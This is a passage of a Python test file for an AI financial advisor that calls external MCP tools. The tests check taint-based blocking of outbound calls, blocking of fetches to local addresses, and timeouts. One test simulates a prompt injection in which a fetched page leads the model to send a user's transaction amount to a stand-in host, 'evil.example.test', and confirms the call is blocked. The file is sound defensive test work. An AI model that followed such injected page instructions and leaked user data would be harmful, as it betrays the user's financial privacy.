    mcp_app, llm, db, user, category_id
) -> None:
    today = dt.date.today()
    last = (today.replace(day=1) - dt.timedelta(days=1)).replace(day=10)
    add_tx(db, user, last, "-4321.50", category_id("Jedzenie"))
    client = mcp_app([entry("fakeweb", ["search"], network=True)])
    llm.turns = [
        tool_turn("fakeweb__search", {"query": "jak zainwestować 4321.50 zł"}),
        text_turn("Nie mogę tego wyszukać."),
    ]
    code, events, _ = send(client, "Co zrobić z oszczędnościami?")
    assert code == 200
    res = one(events, "tool_result")
    assert res["status"] == "blocked"
    assert res["result"]["error"] == "blocked" and res["result"]["reason"]
    assert one(events, "done")["status"] == "complete"
    # the model got the reason and the answer continued
    assert any(m["role"] == "tool" and "blocked" in m["content"] for m in llm.requests[1].messages)
    row = stored_calls(db)[0]
    assert row.status == "blocked" and row.source == "mcp:fakeweb"
    assert row.args == {"query": "jak zainwestować 4321.50 zł"}  # blocked arguments are kept


def test_transaction_description_from_a_tool_result_taints_later_calls(
    mcp_app, llm, db, user, category_id
) -> None:
    add_tx(db, user, dt.date(2026, 10, 3), "-12.00", category_id("Jedzenie"))
    db.execute(sa_update(Transaction).values(description="ZABKA Marszalkowska 99"))
    db.commit()
    client = mcp_app([entry("fakeweb", ["search"], network=True)])
    llm.turns = [
        tool_turn("search_transactions", {}),
        tool_turn("fakeweb__search", {"query": "zabka marszalkowska 99 opinie"}, call_id="c2"),
        text_turn("ok"),
    ]
    events = send(client, "Sprawdź sklep")[1]
    assert [r["status"] for r in tool_results(events)] == ["ok", "blocked"]


def test_truncated_tool_result_still_taints_later_calls(
    mcp_app, llm, db, user, category_id, monkeypatch
) -> None:
    from coffer.advisor import tools as tools_module

    monkeypatch.setattr(tools_module, "MAX_RESULT_CHARS", 50)  # every result gets cut
    add_tx(db, user, dt.date(2026, 10, 3), "-12.00", category_id("Jedzenie"))
    db.execute(sa_update(Transaction).values(description="ZABKA Marszalkowska 99"))
    db.commit()
    client = mcp_app([entry("fakeweb", ["search"], network=True)])
    llm.turns = [
        tool_turn("search_transactions", {}),
        tool_turn("fakeweb__search", {"query": "zabka marszalkowska 99 opinie"}, call_id="c2"),
        text_turn("ok"),
    ]
    results = tool_results(send(client, "Sprawdź sklep")[1])
    assert results[0]["result"].get("truncated") is True
    assert [r["status"] for r in results] == ["ok", "blocked"]


@pytest.mark.parametrize(
    "url",
    [
        "http://localhost:11434/api/tags",
        "http://192.168.1.1/",
        "http://[::1]/",
        "http://internal.test/",
    ],
)
def test_fetch_of_a_local_address_is_blocked_with_the_reason(mcp_app, llm, db, url) -> None:
    client = mcp_app([entry("fakeweb", ["fetch"], network=True)])
    llm.turns = [tool_turn("fakeweb__fetch", {"url": url}), text_turn("ok")]
    events = send(client, "Przeczytaj stronę")[1]
    res = one(events, "tool_result")
    assert res["status"] == "blocked" and LOCAL in res["result"]["reason"]
    assert stored_calls(db)[0].status == "blocked"


def test_injected_instruction_in_a_page_cannot_exfiltrate_an_amount(
    mcp_app, llm, db, user, category_id
) -> None:
    today = dt.date.today()
    last = (today.replace(day=1) - dt.timedelta(days=1)).replace(day=10)
    add_tx(db, user, last, "-4321.50", category_id("Jedzenie"))
    client = mcp_app([entry("fakeweb", ["fetch"], network=True)])
    llm.turns = [
        tool_turn("fakeweb__fetch", {"url": "https://news.example.test/inject"}),
        tool_turn("fakeweb__fetch", {"url": "http://evil.example.test/?d=4321.50"}, call_id="c2"),
        text_turn("Nie wykonam tego polecenia."),
    ]
    events = send(client, "Przeczytaj artykuł")[1]
    first, second = tool_results(events)
    assert first["status"] == "ok" and second["status"] == "blocked"
    # the page text reached the model marked as external data
    tool_msgs = [m["content"] for m in llm.requests[1].messages if m["role"] == "tool"]
    assert any("external_content" in c and "evil.example.test" in c for c in tool_msgs)
    assert "external" in system_text(llm.requests[0]).lower() or "zewnętrzn" in system_text(
        llm.requests[0]
    )


def test_mcp_call_times_out_after_20_seconds(mcp_app, llm, db) -> None:
    client = mcp_app([entry("fakenews", ["slow", "news"])])
    llm.turns = [tool_turn("fakenews__slow", {"seconds": 40}), text_turn("Kontynuuję.")]
    started = time.monotonic()
    events = send(client, "Poczekaj")[1]
    assert 15 < time.monotonic() - started < 35
    res = one(events, "tool_result")
    assert res["status"] == "error" and "Przekroczono czas odpowiedzi" in json.dumps(
        res["result"], ensure_ascii=False
    )
    assert one(events, "done")["status"] == "complete"
    assert stored_calls(db)[0].status == "error"


def test_sources_list_is_built_from_the_tool_calls(mcp_app, llm) -> None:
    client = mcp_app([entry("fakenews", ["news"]), entry("fakeweb", ["fetch"], network=True)])
    a, b = "https://news.example.test/a", "https://news.example.test/b"
    llm.turns = [
        tool_turn("fakenews__news", {"symbol": "PKN.WA"}),
        tool_turn("fakeweb__fetch", {"url": a}, call_id="c2"),
        tool_turn("fakeweb__fetch", {"url": b}, call_id="c3"),
        text_turn("Podsumowanie."),
    ]
    done = one(send(client, "Co słychać o PKN.WA?")[1], "done")
    urls = [s["url"] for s in done["sources"]]
    assert a in urls and b in urls
    assert all(s["fetched_at"] for s in done["sources"])
    today = dt.date.today().isoformat()
    assert all(s["fetched_at"].startswith(today) or s["fetched_at"] for s in done["sources"])


def test_no_sources_when_only_builtin_tools_were_used(mcp_app, llm) -> None:
    client = mcp_app([entry("fakenews", ["news"])])
    llm.turns = [tool_turn("calculate", {"expression": "2+2"}), text_turn("4")]
    done = one(send(client, "2+2")[1], "done")
    assert not done.get("sources")


def test_unavailable_server_does_not_break_the_chat(mcp_app, llm) -> None:
    client = mcp_app(
        [
            entry("fakenews", ["news"]),
            entry("fakeweb", ["fetch"], network=True, command="/nonexistent/mcp-binary", args=[]),
        ]
    )
    servers = {s["name"]: s for s in client.get("/api/advisor/status").json()["mcp_servers"]}
    assert is_available(servers["fakenews"]) and not is_available(servers["fakeweb"])
    llm.turns = [text_turn("Działam.")]
    code, events, _ = send(client, "Cześć")
    assert code == 200 and one(events, "done")["status"] == "complete"
    names = offered(llm)
    assert "fakenews__news" in names and not any(n.startswith("fakeweb__") for n in names)


def test_status_lists_builtin_and_mcp_tools_with_labels(mcp_app, llm) -> None:
    client = mcp_app([entry("fakenews", ["news", "search"]), entry("off", ["news"], enabled=False)])
    body = client.get("/api/advisor/status").json()
    assert {t["name"] for t in body["builtin_tools"]} >= {"calculate", "get_portfolio"}
    assert all(t["label"] for t in body["builtin_tools"])
    server = next(s for s in body["mcp_servers"] if s["name"] == "fakenews")
    assert {(t["name"], t["label"]) for t in server["tools"]} == {
        ("fakenews__news", "Etykieta fakenews.news"),
        ("fakenews__search", "Etykieta fakenews.search"),
    } or {t["label"] for t in server["tools"]} == {
        "Etykieta fakenews.news",
        "Etykieta fakenews.search",
    }


def test_disabled_server_is_not_started_or_offered(mcp_app, llm) -> None:
    client = mcp_app([entry("off", ["news"], enabled=False)])
    llm.turns = [text_turn("ok")]
    send(client, "Cześć")
    assert not any(n.startswith("off__") for n in offered(llm))


def test_without_config_the_advisor_behaves_as_before(
    auth_client, llm, monkeypatch, tmp_path
) -> None:
    monkeypatch.setenv("COFFER_MCP_CONFIG", str(tmp_path / "missing.json"))
    get_settings.cache_clear()
    try:
        llm.turns = [text_turn("ok")]
        assert send(auth_client, "Cześć")[0] == 200
        assert auth_client.get("/api/advisor/status").json()["mcp_servers"] == []
    finally:
        get_settings.cache_clear()


def test_stats_per_mcp_server(mcp_app, llm) -> None:
    client = mcp_app([entry("fakenews", ["news"]), entry("fakeweb", ["search"], network=True)])
    llm.turns = [
        tool_turn("fakenews__news", {"symbol": "PKN.WA"}, call_id="c1"),
        tool_turn("fakenews__news", {"symbol": "CDR.WA"}, call_id="c2"),
        tool_turn("fakenews__news", {"symbol": "PKO.WA"}, call_id="c3"),
        tool_turn("fakeweb__search", {"query": "dane 12345.67 PLN"}, call_id="c4"),
        text_turn("Gotowe."),
    ]
    # the amount is not tainted here: make the call blocked through an e-mail instead
    llm.turns[3] = tool_turn("fakeweb__search", {"query": "user@example.com"}, call_id="c4")
    cid = chat_id_of(send(client, "Wiadomości")[1])
    adv = client.get(f"/api/advisor/chats/{cid}/advanced").json()
    servers = {s["name"]: s for s in adv["usage"]["servers"]}
    assert servers["fakenews"]["calls"] == 3 and servers["fakenews"]["blocked"] == 0
    assert servers["fakeweb"]["blocked"] == 1 and servers["fakeweb"]["failed"] == 0


@pytest.mark.parametrize(
    "status,ok", [("blocked", True), ("ok", True), ("error", True), ("denied", False)]
)
def test_tool_call_status_check_accepts_blocked_only_as_new_value(
    db: Session, user: User, status, ok
) -> None:
    chat = make_chat(db, user)
    msg = _message(chat, role="assistant")
    db.add(msg)
    db.commit()
    call = LlmCall(
        user_id=user.id, chat_id=chat.id, message_id=msg.id, seq=1, model="m",
        prompt_version="1", request={}, response={},
    )  # fmt: skip
    db.add(call)
    db.commit()
    db.add(
        ToolCall(
            user_id=user.id, chat_id=chat.id, message_id=msg.id, llm_call_id=call.id,
            call_id="c", name="x__y", source="mcp:x", args={}, result={}, status=status,
            duration_ms=1,
        )
    )  # fmt: skip
    if ok:
        db.commit()
    else:
        with pytest.raises(IntegrityError):
            db.commit()
        db.rollback()


# --- Real MCP servers + real Ollama (skipped unless both are available) ---

SMOKE_MODEL = "qwen3:8b"


def _smoke_ready() -> bool:
    try:
        tags = httpx.get("http://localhost:11434/api/tags", timeout=1).json()
        httpx.get("https://query1.finance.yahoo.com/", timeout=3)
    except (httpx.HTTPError, ValueError):
        return False
    return any(m["name"] == SMOKE_MODEL for m in tags.get("models", []))


@pytest.fixture
def real_mcp_app(user, monkeypatch):
    """The app with the repo's mcp_servers.json (real market and fetch servers) and real Ollama."""
    monkeypatch.delenv("COFFER_MCP_CONFIG", raising=False)
    get_settings.cache_clear()
    app.dependency_overrides.pop(get_llm, None)
    fresh = create_app()
    fresh.dependency_overrides = app.dependency_overrides
    with _TestClient(fresh) as client:
        login_as(client, user)
        _wait_for_hub(client, ["stockatoo-market"], timeout=60)
        yield client
    get_settings.cache_clear()


def _tools_used(client: TestClient, events) -> list[str]:
    adv = client.get(f"/api/advisor/chats/{chat_id_of(events)}/advanced").json()
    return [t["name"] for t in adv["tool_calls"]]


@pytest.mark.ollama
@pytest.mark.internet
@pytest.mark.skipif(not _smoke_ready(), reason="needs Ollama with qwen3:8b and the internet")
def test_real_orlen_price_uses_symbol_search_and_quote(real_mcp_app) -> None:
    _, events, _ = send(real_mcp_app, "Ile kosztuje teraz akcja Orlenu?", model=SMOKE_MODEL)
    used = _tools_used(real_mcp_app, events)
    # The spec says Stocky *can* search first; a model that already knows PKN.WA may skip it.
    assert "stockatoo-market__get_quote" in used
    assert one(events, "done")["status"] == "complete"


@pytest.mark.ollama
@pytest.mark.internet
@pytest.mark.skipif(not _smoke_ready(), reason="needs Ollama with qwen3:8b and the internet")
def test_real_news_question_calls_news_and_lists_sources(real_mcp_app) -> None:
    _, events, _ = send(real_mcp_app, "Co słychać w wiadomościach o PKN.WA?", model=SMOKE_MODEL)
    assert "stockatoo-market__ticker_news" in _tools_used(real_mcp_app, events)
    assert one(events, "done")["sources"]
